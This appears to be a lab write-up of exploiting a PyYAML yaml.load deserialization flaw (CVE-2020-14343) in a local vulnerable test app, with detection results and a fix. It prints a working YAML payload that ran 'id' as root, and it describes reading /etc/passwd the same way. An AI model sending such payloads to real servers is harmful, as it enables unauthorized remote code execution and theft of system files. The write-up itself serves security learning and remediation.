# Scenario 4: PyYAML RCE via /load endpoint

## Vulnerability
PyYAML 5.3.1 (CVE-2020-14343, CRITICAL)
app.py uses yaml.load(request.data, Loader=yaml.Loader)
Loader=yaml.Loader allows arbitrary Python object instantiation

## Steps
1. Built vuln-app-v1 locally (Docker noted API_KEY secret during build)
2. Ran container on port 5000
3. Sent benign payload: name: test → returned {'name': 'test'} (control)
4. Sent exploit payload: !!python/object/apply:subprocess.check_output [["id"]]
5. Response: b'uid=0(root) gid=0(root) groups=0(root)\n'
6. Sent second payload: cat /etc/passwd → full file returned

## Impact
Unauthenticated remote code execution as root.
Any POST to /load with a crafted YAML payload executes arbitrary commands.
Trivy detected the CVE; Semgrep detected the unsafe yaml.load call.
This scenario closes the loop: detection (scan) → exploitation (proof).

## Bonus finding
Docker BuildKit flagged API_KEY in Dockerfile during build
(SecretsUsedInArgOrEnv warning, line 6)

## Fix (Phase 5)
- Replace yaml.load() with yaml.safe_load() in app.py
- Update PyYAML to >= 5.4 in requirements.txt
